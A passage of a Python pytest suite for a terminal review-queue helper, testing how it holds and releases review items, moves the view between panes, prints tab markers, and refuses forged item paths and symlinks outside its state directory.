            "review: not in a git repository",
            2,
            id="outside_a_git_repository",
        ),
        pytest.param(
            ["held", "x"],
            {},
            None,
            DISPATCH_USAGE,
            2,
            id="the_arguments_are_refused_before_git",
        ),
    ],
)
def test_held_refuses_before_any_terminal_action_or_write(
    helper, tmp_path, workdir, argv, env_overrides, project, stderr, code
):
    env = environment(tmp_path, **{**P_ENV, **env_overrides})
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal()

    got = run(helper, argv, env, terminal, project=project)

    assert got == outcome(exit_code=code, stderr=stderr + "\n", items=[first(workdir)])


def b_ends_with_c_still_held(root, env, *more):
    """b.md (released earlier) is open for pane B7; c.md is still held from a.md's notes."""
    store(env, first(root, state="submitted"))
    store(env, p_second(root, state="open", held_for="wf-A: first"), SECOND_NOTES, "i2")
    store(env, p_third(root, **HELD), item_id="i3")


RE_HELD = {"state": "held", "held_for": "wf-B: second"}


def held_1_message():
    return "# wf-B: second\nT2\nreview: held 1 item for recheck; run review held"


def test_an_item_still_held_is_held_again_for_the_newest_notes_and_counted(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    b_ends_with_c_still_held(workdir, env)
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, ["end", str(queue_dir(env) / "i2"), "saved"], env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(held_1_message(), block="B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
            p_third(workdir, **RE_HELD),
        ],
    )


def test_a_still_held_item_and_a_queued_one_of_the_pane_are_both_held_and_counted(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    b_ends_with_c_still_held(workdir, env)
    store(env, fourth(workdir, block="B7"), item_id="i4")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, ["end", str(queue_dir(env) / "i2"), "saved"], env, terminal)

    assert got == outcome(
        terminal_calls=[
            send_call(
                "# wf-B: second\nT2\nreview: held 2 items for recheck; run review held",
                block="B7",
            )
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
            p_third(workdir, **RE_HELD),
            fourth(workdir, block="B7", **RE_HELD),
        ],
    )


def test_another_panes_held_item_keeps_its_held_for_and_is_not_counted(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    b_ends_with_c_still_held(workdir, env)
    store(env, fourth(workdir, **HELD), item_id="i4")
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, ["end", str(queue_dir(env) / "i2"), "saved"], env, terminal)

    assert got == outcome(
        terminal_calls=[send_call(held_1_message(), block="B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
            p_third(workdir, **RE_HELD),
            fourth(workdir, **HELD),
        ],
    )


def test_a_failed_send_leaves_a_still_held_item_held_for_the_earlier_notes(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    b_ends_with_c_still_held(workdir, env)
    terminal = ScriptedTerminal(send_notes_to_asker=helper.TerminalError("boom"))

    got = run(helper, ["end", str(queue_dir(env) / "i2"), "saved"], env, terminal)

    assert got == outcome(
        exit_code=1,
        stdout=saved_message(env, f"{STAMP}-wf-B.md", block="B7"),
        terminal_calls=[send_call(held_1_message(), block="B7")],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="unsent", held_for="wf-A: first"),
            p_third(workdir, **HELD),
        ],
        unsent={f"{STAMP}-wf-B.md": "# wf-B: second\nT2\n"},
    )


def test_the_waiting_screen_names_the_newest_notes_after_an_item_is_held_again(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    b_ends_with_c_still_held(workdir, env)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None, find_review_tab=found_tab(helper), label_tab=None
    )
    vim = ScriptedVim(ending(helper, env, terminal, "i2", "saved"))

    got = run_watching(helper, edit_argv(env, "i2"), env, terminal, vim, ScriptedKeys())

    assert got == outcome(
        exit_code=None,
        stdout=screen("waiting: wf-B: second rechecking 1 item (r releases all)"),
        terminal_calls=[
            send_call(held_1_message(), block="B7"),
            FIND_CALL,
            label_call("review: proj-x (1)"),
        ],
        vim_calls=[
            vim_call(env, "i2", p_second(workdir, state="open", held_for="wf-A: first"))
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
            p_third(workdir, **RE_HELD),
        ],
    )


# Moving the view: to the review that opens for the pane the human is in, and
# back to the pane that queued the last review when the tab ends. The active
# pane is read back from the terminal; a pane the human is not in is "O1".

TAB_PANE_CALL = ("tab_pane", "S1", "w9")
SHOW_TAB_PANE_CALL = ("show_pane", "S1", "BP9")
OPENS_FOR_ASKER = {
    "session_name": "planning",
    "find_review_tab": None,
    "open_review_tab": "w9",
    "place_tab_after_asker": None,
}


def test_open_shows_the_review_tab_pane_when_the_human_is_in_the_asking_pane(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        **OPENS_FOR_ASKER, active_pane="B1", tab_pane="BP9", show_pane=None
    )

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
            TAB_PANE_CALL,
            SHOW_TAB_PANE_CALL,
        ],
    )


def test_open_shows_nothing_when_the_human_is_in_another_pane(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(**OPENS_FOR_ASKER, active_pane="O1")

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            OPEN_CALL,
            place_call(),
            ACTIVE_CALL,
        ],
    )


def test_a_request_that_queues_behind_an_open_tab_moves_the_view_nowhere_and_does_not_look(
    helper, tmp_path, workdir
):
    env = environment(tmp_path, REX_BLOCK="B3")
    store(env, first(workdir))
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=found_tab(helper),
        label_tab=None,
        active_pane="B3",
        tab_pane="BP9",
        show_pane=None,
    )

    got = run(helper, open_argv(file="b.md", thread="wf-B: second"), env, terminal)

    assert got == outcome(
        stdout="review: queued wf-B: second (2 in queue)\n",
        terminal_calls=[
            SESSION_NAME_CALL,
            FIND_CALL,
            label_call("review: proj-x (2) from planning"),
        ],
        items=[first(workdir), queued_now(workdir, block="B3")],
    )


REMOTE_CONTROL_OFF_BP9 = (
    "review: cannot show pane BP9; turn on Remote Control "
    "in Rex Settings, under Rex Server\n"
)
COULD_NOT_MOVE = "review: could not move the view: boom\n"


@pytest.mark.parametrize(
    "failing, calls, stderr",
    [
        pytest.param(
            lambda h: {"active_pane": h.TerminalError("boom")},
            [ACTIVE_CALL],
            COULD_NOT_MOVE,
            id="the_active_pane_cannot_be_read",
        ),
        pytest.param(
            lambda h: {"active_pane": "B1", "tab_pane": h.TerminalError("boom")},
            [ACTIVE_CALL, TAB_PANE_CALL],
            COULD_NOT_MOVE,
            id="the_review_tab_pane_cannot_be_read",
        ),
        pytest.param(
            lambda h: {
                "active_pane": "B1",
                "tab_pane": "BP9",
                "show_pane": h.RemoteControlOff("off"),
            },
            [ACTIVE_CALL, TAB_PANE_CALL, SHOW_TAB_PANE_CALL],
            REMOTE_CONTROL_OFF_BP9,
            id="remote_control_is_off",
        ),
        pytest.param(
            lambda h: {
                "active_pane": "B1",
                "tab_pane": "BP9",
                "show_pane": h.PaneGone("gone"),
            },
            [ACTIVE_CALL, TAB_PANE_CALL, SHOW_TAB_PANE_CALL],
            "review: pane BP9 is gone\n",
            id="the_pane_is_gone",
        ),
        pytest.param(
            lambda h: {
                "active_pane": "B1",
                "tab_pane": "BP9",
                "show_pane": h.TerminalError("boom"),
            },
            [ACTIVE_CALL, TAB_PANE_CALL, SHOW_TAB_PANE_CALL],
            COULD_NOT_MOVE,
            id="showing_the_pane_fails_otherwise",
        ),
    ],
)
def test_open_still_opens_the_review_and_exits_zero_when_the_view_cannot_be_moved(
    helper, tmp_path, workdir, failing, calls, stderr
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(**OPENS_FOR_ASKER, **failing(helper))

    got = run(helper, open_argv(), env, terminal)

    assert got == opened(
        workdir,
        stderr=stderr,
        terminal_calls=[SESSION_NAME_CALL, FIND_CALL, OPEN_CALL, place_call(), *calls],
    )


SEND_A = send_call("# wf-A: first\nT1", block="B7")
SHOW_B7_CALL = ("show_pane", "S1", "B7")
END_ACTIVE_CALL = ("active_pane", "S9")
END_TAB_PANE_CALL = ("tab_pane", "S9", "w3")


def end_tab(helper):
    """The review tab at the end, in a session no review was asked from: S9."""
    return found_tab(helper, tab_id="w3", session="S9")


def test_the_end_shows_the_pane_that_queued_the_last_review_when_the_human_is_in_the_tab(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None,
        find_review_tab=end_tab(helper),
        active_pane="TP3",
        tab_pane="TP3",
        show_pane=None,
    )
    vim = ScriptedVim(ending_saved(helper, env, terminal))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            SEND_A,
            FIND_CALL,
            END_ACTIVE_CALL,
            END_TAB_PANE_CALL,
            SHOW_B7_CALL,
        ],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="submitted")],
    )


def test_the_end_shows_nothing_when_the_human_is_in_another_pane(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(
        send_notes_to_asker=None,
        find_review_tab=end_tab(helper),
        active_pane="O1",
        tab_pane="TP3",
    )
    vim = ScriptedVim(ending_saved(helper, env, terminal))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[SEND_A, FIND_CALL, END_ACTIVE_CALL, END_TAB_PANE_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="submitted")],
    )


def test_the_end_moves_nothing_and_asks_nothing_more_when_the_review_tab_is_gone(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(send_notes_to_asker=None, find_review_tab=None)
    vim = ScriptedVim(ending_saved(helper, env, terminal))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[SEND_A, FIND_CALL],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="submitted")],
    )


def test_the_end_shows_the_pane_of_the_last_item_when_two_panes_queued_reviews(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, second(workdir), notes=SECOND_NOTES, item_id="i3")
    terminal = ScriptedTerminal(
        send_notes_to_asker=None,
        find_review_tab=end_tab(helper),
        label_tab=None,
        active_pane="TP3",
        tab_pane="TP3",
        show_pane=None,
    )
    vim = ScriptedVim(
        ending_saved(helper, env, terminal),
        ending(helper, env, terminal, "i3", "saved"),
    )

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        terminal_calls=[
            SEND_A,
            FIND_CALL,
            label_call("review: proj-x (1) from planning", tab_id="w3", session="S9"),
            send_call("# wf-B: second\nT2", block="B8"),
            FIND_CALL,
            END_ACTIVE_CALL,
            END_TAB_PANE_CALL,
            ("show_pane", "S1", "B8"),
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(env, "i3", second(workdir)),
        ],
        items=[
            first(workdir, state="submitted"),
            second(workdir, state="submitted"),
        ],
    )


def test_the_end_moves_the_view_only_once_the_held_items_are_released_and_the_last_one_ends(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    store(env, p_second(workdir), notes=SECOND_NOTES, item_id="i2")
    terminal = ScriptedTerminal(
        send_notes_to_asker=None,
        find_review_tab=end_tab(helper),
        label_tab=None,
        active_pane="TP3",
        tab_pane="TP3",
        show_pane=None,
    )
    vim = ScriptedVim(
        ending_saved(helper, env, terminal),
        ending(helper, env, terminal, "i2", "saved"),
    )

    got = run_watching(helper, edit_argv(env), env, terminal, vim, ScriptedKeys("r"))

    assert got == outcome(
        stdout=screen("waiting: wf-A: first rechecking 1 item (r releases all)"),
        terminal_calls=[
            send_call(
                "# wf-A: first\nT1\nreview: held 1 item for recheck; run review held",
                block="B7",
            ),
            FIND_CALL,
            label_call("review: proj-x (1)", tab_id="w3", session="S9"),
            FIND_CALL,
            label_call("review: proj-x (1) from planning", tab_id="w3", session="S9"),
            send_call("# wf-B: second\nT2", block="B7"),
            FIND_CALL,
            END_ACTIVE_CALL,
            END_TAB_PANE_CALL,
            SHOW_B7_CALL,
        ],
        vim_calls=[
            vim_call(env, ITEM_ID, first(workdir)),
            vim_call(
                env, "i2", p_second(workdir, state="open", held_for="wf-A: first")
            ),
        ],
        items=[
            first(workdir, state="submitted"),
            p_second(workdir, state="submitted", held_for="wf-A: first"),
        ],
    )


def test_a_hung_up_tab_neither_looks_for_the_review_tab_nor_moves_the_view(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal()
    vim = ScriptedVim(hung_up)

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir)],
    )


def test_a_vim_that_cannot_run_neither_looks_for_the_review_tab_nor_moves_the_view(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(file="/work/plan.md", block="B7"))
    terminal = ScriptedTerminal(send_notes_to_asker=None)
    vim = ScriptedVim(FileNotFoundError("no vim here"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == refused(
        "review: cannot run vim: no vim here\n",
        1,
        terminal_calls=[send_call(ABORT, block="B7")],
        vim_calls=[vim_call(env, ITEM_ID, item(file="/work/plan.md"))],
        items=[
            item(file="/work/plan.md", block="B7", state="aborted", abort_sent=True)
        ],
    )


def test_a_wait_that_never_ran_vim_neither_looks_for_the_review_tab_nor_moves_the_view(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    store(env, first(workdir, state="submitted"))
    terminal = ScriptedTerminal()

    got = run(helper, ["wait", str(queue_dir(env)), TOKEN], env, terminal)

    assert got == outcome(items=[first(workdir, state="submitted")])


REMOTE_CONTROL_OFF_B7 = (
    "review: cannot show pane B7; turn on Remote Control "
    "in Rex Settings, under Rex Server\n"
)


@pytest.mark.parametrize(
    "failing, calls, stderr",
    [
        pytest.param(
            lambda h: {"find_review_tab": h.TerminalError("boom")},
            [],
            COULD_NOT_MOVE,
            id="the_review_tab_cannot_be_looked_up",
        ),
        pytest.param(
            lambda h: {
                "find_review_tab": end_tab(h),
                "active_pane": h.TerminalError("boom"),
            },
            [END_ACTIVE_CALL],
            COULD_NOT_MOVE,
            id="the_active_pane_cannot_be_read",
        ),
        pytest.param(
            lambda h: {
                "find_review_tab": end_tab(h),
                "active_pane": "TP3",
                "tab_pane": h.TerminalError("boom"),
            },
            [END_ACTIVE_CALL, END_TAB_PANE_CALL],
            COULD_NOT_MOVE,
            id="the_review_tab_pane_cannot_be_read",
        ),
        pytest.param(
            lambda h: {
                "find_review_tab": end_tab(h),
                "active_pane": "TP3",
                "tab_pane": "TP3",
                "show_pane": h.PaneGone("gone"),
            },
            [END_ACTIVE_CALL, END_TAB_PANE_CALL, SHOW_B7_CALL],
            "",
            id="the_pane_is_gone_and_the_view_stays_where_rex_puts_it",
        ),
        pytest.param(
            lambda h: {
                "find_review_tab": end_tab(h),
                "active_pane": "TP3",
                "tab_pane": "TP3",
                "show_pane": h.RemoteControlOff("off"),
            },
            [END_ACTIVE_CALL, END_TAB_PANE_CALL, SHOW_B7_CALL],
            REMOTE_CONTROL_OFF_B7,
            id="remote_control_is_off",
        ),
        pytest.param(
            lambda h: {
                "find_review_tab": end_tab(h),
                "active_pane": "TP3",
                "tab_pane": "TP3",
                "show_pane": h.TerminalError("boom"),
            },
            [END_ACTIVE_CALL, END_TAB_PANE_CALL, SHOW_B7_CALL],
            COULD_NOT_MOVE,
            id="showing_the_pane_fails_otherwise",
        ),
    ],
)
def test_the_end_exits_zero_when_the_view_cannot_be_moved(
    helper, tmp_path, workdir, failing, calls, stderr
):
    env = environment(tmp_path)
    store(env, first(workdir), notes=FIRST_NOTES)
    terminal = ScriptedTerminal(send_notes_to_asker=None, **failing(helper))
    vim = ScriptedVim(ending_saved(helper, env, terminal))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert got == outcome(
        stderr=stderr,
        terminal_calls=[SEND_A, FIND_CALL, *calls],
        vim_calls=[vim_call(env, ITEM_ID, first(workdir))],
        items=[first(workdir, state="submitted")],
    )


# Marking the review tab: `mark` prints the port's waiting marker when the human
# is not in the review tab's pane; `unmark` prints the port's clear marker.

MARK = "<waiting marker>"
CLEAR = "<clear marker>"


def mark_argv(env, item_id=ITEM_ID):
    return ["mark", str(queue_dir(env) / item_id)]


def unmark_argv(env, item_id=ITEM_ID):
    return ["unmark", str(queue_dir(env) / item_id)]


def mark_calls(session="S1"):
    return [FIND_CALL, ("active_pane", session), ("tab_pane", session, "w3")]


def test_mark_prints_the_waiting_marker_of_the_thread_when_the_human_is_not_in_the_tab_pane(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper),
        active_pane="O1",
        tab_pane="TP3",
        waiting_marker=MARK,
    )

    got = run(helper, mark_argv(env), env, terminal)

    assert got == outcome(
        stdout=MARK,
        terminal_calls=[*mark_calls(), ("waiting_marker", THREAD)],
        items=[item()],
    )


def test_mark_asks_for_the_marker_of_the_thread_the_item_recorded(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item(thread="wf-Q: other"))
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper),
        active_pane="O1",
        tab_pane="TP3",
        waiting_marker=MARK,
    )

    got = run(helper, mark_argv(env), env, terminal)

    assert got.terminal_calls[-1] == ("waiting_marker", "wf-Q: other")


def test_mark_compares_the_panes_in_the_session_of_the_review_tab_not_the_askers(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper, session="S2"),
        active_pane="O1",
        tab_pane="TP3",
        waiting_marker=MARK,
    )

    got = run(helper, mark_argv(env), env, terminal)

    assert got.terminal_calls == [*mark_calls("S2"), ("waiting_marker", THREAD)]


def test_mark_prints_nothing_when_the_human_is_in_the_tab_pane(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(
        find_review_tab=found_tab(helper), active_pane="TP3", tab_pane="TP3"
    )

    got = run(helper, mark_argv(env), env, terminal)

    assert got == outcome(terminal_calls=mark_calls(), items=[item()])


def test_mark_prints_nothing_when_no_review_tab_is_found(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(find_review_tab=None)

    got = run(helper, mark_argv(env), env, terminal)

    assert got == outcome(terminal_calls=[FIND_CALL], items=[item()])


def fake_session(tmp_path, active_block):
    """Session S1 on the stateful fake: asker B1 in tab W2, the human in `active_block`.

    The human's pane is in the session's first (active) tab; for B1 that tab
    is W2 itself.
    """
    fake = FakeTerminal(tmp_path / "fake.json")
    first = fake.add_session("S1", "planning")
    asker_tab = first if active_block == "B1" else fake.add_tab("S1", "W2")
    fake.put_block_in_tab("S1", "B1", asker_tab)
    if active_block != "B1":
        fake.put_block_in_tab("S1", active_block, first)
    return fake


def open_then_mark(helper, tmp_path, fake):
    """Run `review open` then `review mark` of the item it created; mark's stdout."""
    env = environment(tmp_path)
    (tmp_path / "plan.md").write_text("plan\n")
    opened_out = io.StringIO()
    for argv, out in (
        (open_argv(str(tmp_path / "plan.md")), opened_out),
        (None, io.StringIO()),
    ):
        if argv is None:
            argv = ["mark", str(next(queue_dir(env).iterdir()))]
            marked = out
        helper.main(
            argv,
            env,
            fake,
            HELPER,
            out,
            io.StringIO(),
            now=lambda: NOW,
            project=lambda: PROJECT_PATH,
            root=state_root_of(env),
            new_token=lambda: TOKEN,
        )
    return marked.getvalue()


def test_a_review_opened_while_the_human_is_elsewhere_is_marked(helper, tmp_path):
    fake = fake_session(tmp_path, "O1")

    got = open_then_mark(helper, tmp_path, fake)

    assert got == fake.waiting_marker(THREAD)


def test_a_review_the_human_was_moved_to_is_not_marked(helper, tmp_path):
    fake = fake_session(tmp_path, "B1")

    got = (
        open_then_mark(helper, tmp_path, fake),
        fake.active_pane("S1") == fake.tab_pane("S1", fake.find_review_tab(PROJECT).id),
    )

    assert got == ("", True)


class LockProbingTerminal(ScriptedTerminal):
    """Records, on the first find, whether the queue's lock was held by someone else.

    Reading it back is the only way to see the lock at that moment: a held
    lock leaves no output, and a run that waits for a lock cannot be timed
    deterministically.
    """

    def __init__(self, lock_path, **scripted):
        super().__init__(**scripted)
        self.lock_path = lock_path
        self.lock_was_held = None

    def find_review_tab(self, project):
        with open(self.lock_path, "w") as probe:
            try:
                fcntl.flock(probe, fcntl.LOCK_EX | fcntl.LOCK_NB)
                self.lock_was_held = False
            except BlockingIOError:
                self.lock_was_held = True
        return super().find_review_tab(project)


def test_mark_looks_for_the_tab_while_it_holds_the_queue_lock(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item())
    queue = queue_dir(env)
    terminal = LockProbingTerminal(
        queue.parent / f"{queue.name}.lock", find_review_tab=None
    )

    run(helper, mark_argv(env), env, terminal)

    assert terminal.lock_was_held is True


@pytest.mark.parametrize(
    "failing, calls",
    [
        pytest.param("find_review_tab", [FIND_CALL], id="finding_the_tab"),
        pytest.param(
            "active_pane", [FIND_CALL, ACTIVE_CALL], id="asking_the_active_pane"
        ),
        pytest.param(
            "tab_pane",
            [FIND_CALL, ACTIVE_CALL, ("tab_pane", "S1", "w3")],
            id="asking_the_tab_pane",
        ),
    ],
)
def test_mark_reports_a_terminal_failure_on_stderr_and_prints_no_marker(
    helper, tmp_path, failing, calls
):
    env = environment(tmp_path)
    store(env, item())
    scripted = {
        "find_review_tab": found_tab(helper),
        "active_pane": "O1",
        "tab_pane": "TP3",
        failing: helper.TerminalError("boom"),
    }
    terminal = ScriptedTerminal(**scripted)

    got = run(helper, mark_argv(env), env, terminal)

    assert got == outcome(
        exit_code=1, stderr="review: boom\n", terminal_calls=calls, items=[item()]
    )


def test_unmark_prints_the_clear_marker(helper, tmp_path):
    env = environment(tmp_path)
    store(env, item())
    terminal = ScriptedTerminal(clear_marker=CLEAR)

    got = run(helper, unmark_argv(env), env, terminal)

    assert got == outcome(
        stdout=CLEAR, terminal_calls=[("clear_marker",)], items=[item()]
    )


@pytest.mark.parametrize(
    "argv",
    [
        pytest.param(["mark"], id="mark_without_an_item"),
        pytest.param(["mark", "a", "b"], id="mark_with_two_arguments"),
        pytest.param(["unmark"], id="unmark_without_an_item"),
        pytest.param(["unmark", "a", "b"], id="unmark_with_two_arguments"),
    ],
)
def test_mark_and_unmark_with_a_wrong_argument_count_are_the_usage_line(
    helper, tmp_path, argv
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal()

    got = run(helper, argv, env, terminal)

    assert got == refused(USAGE + "\n", 2)


def forged_item(tmp_path, where="elsewhere/q/i1", stored=None):
    """An item directory with a valid item.json outside the state root."""
    directory = tmp_path / where
    directory.mkdir(parents=True)
    path = directory / "item.json"
    path.write_text(json.dumps({**item(), "id": directory.name, **(stored or {})}))
    return directory


def forged_item_command(command):
    return {
        "end saved": lambda d: ["end", str(d), "saved"],
        "end discarded": lambda d: ["end", str(d), "discarded"],
        "show": lambda d: ["show", str(d)],
        "mark": lambda d: ["mark", str(d)],
        "edit": lambda d: ["edit", str(d), TOKEN],
    }[command]


@pytest.mark.parametrize(
    "command",
    [
        pytest.param("end saved", id="end_saved"),
        pytest.param("end discarded", id="end_discarded"),
        pytest.param("show", id="show"),
        pytest.param("mark", id="mark"),
        pytest.param("edit", id="edit"),
    ],
)
def test_an_internal_command_refuses_an_item_directory_outside_the_state_root(
    helper, tmp_path, command
):
    env = environment(tmp_path)
    directory = forged_item(tmp_path)
    before = (directory / "item.json").read_text()
    (directory / "notes.md").write_text("notes\n")
    terminal = ScriptedTerminal()
    vim = ScriptedVim()

    got = run(helper, forged_item_command(command)(directory), env, terminal, vim)

    assert (got, (directory / "item.json").read_text()) == (
        refused(f"review: not a review item: {directory}\n", 2),
        before,
    )


def test_end_refuses_an_item_directory_under_the_unsent_directory(helper, tmp_path):
    env = environment(tmp_path)
    directory = forged_item(tmp_path, where="state/rex-review/unsent/i1")
    out, err = io.StringIO(), io.StringIO()

    code = helper.main(
        ["end", str(directory), "saved"],
        env,
        ScriptedTerminal(),
        HELPER,
        out,
        err,
        now=lambda: NOW,
        root=state_root_of(env),
    )

    assert (code, err.getvalue()) == (
        2,
        f"review: not a review item: {directory}\n",
    )


def test_end_refuses_an_item_directory_reached_through_a_symlink_that_leaves_the_root(
    helper, tmp_path
):
    env = environment(tmp_path)
    directory = forged_item(tmp_path)
    state_root_of(env).mkdir(parents=True)
    (state_root_of(env) / QUEUE_KEYS[PROJECT_PATH]).symlink_to(directory.parent)
    given = queue_dir(env) / "i1"
    terminal = ScriptedTerminal()

    got = run(helper, ["end", str(given), "saved"], env, terminal)

    assert (got.exit_code, got.stderr, got.terminal_calls) == (
        2,
        f"review: not a review item: {given}\n",
        [],
    )


def test_wait_refuses_a_queue_directory_outside_the_state_root(helper, tmp_path):
    env = environment(tmp_path)
    queue = forged_item(tmp_path).parent
    terminal = ScriptedTerminal()

    got = run(helper, ["wait", str(queue), TOKEN], env, terminal)

    assert got == refused(f"review: not a review queue: {queue}\n", 2)


def test_wait_refuses_the_unsent_directory_as_a_queue(helper, tmp_path):
    env = environment(tmp_path)
    unsent = unsent_dir(env)
    unsent.mkdir(parents=True)
    terminal = ScriptedTerminal()

    got = run(helper, ["wait", str(unsent), TOKEN], env, terminal)

    assert got == refused(f"review: not a review queue: {unsent}\n", 2, unsent={})


def test_wait_refuses_a_queue_reached_through_a_symlink_that_leaves_the_root(
    helper, tmp_path
):
    env = environment(tmp_path)
    queue = forged_item(tmp_path).parent
    state_root_of(env).mkdir(parents=True)
    given = state_root_of(env) / "link"
    given.symlink_to(queue)
    terminal = ScriptedTerminal()

    got = run(helper, ["wait", str(given), TOKEN], env, terminal)

    assert got == refused(f"review: not a review queue: {given}\n", 2)


def test_a_write_keeps_only_the_known_item_keys(helper, tmp_path):
    env = environment(tmp_path)
    directory = store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    stored = json.loads((directory / "item.json").read_text())
    (directory / "item.json").write_text(json.dumps({**stored, "extra": "x"}))
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert got.items == [item(block="B7", state="submitted")]


def test_a_write_never_follows_a_symlink_at_the_temporary_file(helper, tmp_path):
    env = environment(tmp_path)
    directory = store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    target = tmp_path / "victim"
    target.write_text("keep\n")
    (directory / "item.json.tmp").symlink_to(target)
    terminal = ScriptedTerminal(send_notes_to_asker=None)

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert (got.items, target.read_text()) == (
        [item(block="B7", state="submitted")],
        "keep\n",
    )


def without_os_detail(got, prefix):
    return replace(got, stderr=got.stderr[: len(prefix)])


def test_a_symlink_at_the_queue_lock_is_not_followed_and_stops_the_command(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, item(block="B7"), notes=f"# {THREAD}\nT1\n")
    target = tmp_path / "victim"
    lock = state_root_of(env) / f"{QUEUE_KEYS[PROJECT_PATH]}.lock"
    lock.symlink_to(target)
    prefix = f"review: cannot lock {queue_dir(env)}"
    terminal = ScriptedTerminal()

    got = run(helper, end_argv(env, "saved"), env, terminal)

    assert (without_os_detail(got, prefix), target.exists()) == (
        refused(prefix, 1, items=[item(block="B7")]),
        False,
    )


def test_a_symlink_at_the_closing_marker_is_not_followed_and_stops_the_command(
    helper, tmp_path
):
    env = environment(tmp_path)
    store(env, first(tmp_path), notes=FIRST_NOTES)
    target = tmp_path / "victim"
    marker = state_root_of(env) / f"{QUEUE_KEYS[PROJECT_PATH]}.closing"
    marker.symlink_to(target)
    terminal = ScriptedTerminal(find_review_tab=None, send_notes_to_asker=None)
    vim = ScriptedVim(ending(helper, env, terminal, ITEM_ID, "saved"))

    got = run(helper, edit_argv(env), env, terminal, vim)

    assert (got.exit_code, target.exists()) == (1, False)


def test_reading_an_item_of_an_unknown_shape_does_not_print_its_contents(
    helper, tmp_path
):
    env = environment(tmp_path)
    directory = store(env, item(), notes="n\n")
    (directory / "item.json").write_text(json.dumps({"secret": "hunter2"}))
    terminal = ScriptedTerminal()
    out, err = io.StringIO(), io.StringIO()

    code = helper.main(
        end_argv(env, "saved"),
        env,
        terminal,
        HELPER,
        out,
        err,
        now=lambda: NOW,
        root=state_root_of(env),
    )

    assert (
        code,
        err.getvalue(),
        json.loads((directory / "item.json").read_text()),
        terminal.calls,
    ) == (
        1,
        f"review: cannot read {directory / 'item.json'}: unknown item shape\n",
        {"secret": "hunter2"},
        [],
    )


def test_open_records_the_hash_of_the_tabs_token_beside_the_queue(
    helper, tmp_path, workdir
):
    env = environment(tmp_path)
    terminal = ScriptedTerminal(
        session_name="planning",
        find_review_tab=None,
        open_review_tab="w9",
        place_tab_after_asker=None,
        active_pane="O1",
    )

    run(helper, open_argv(), env, terminal)

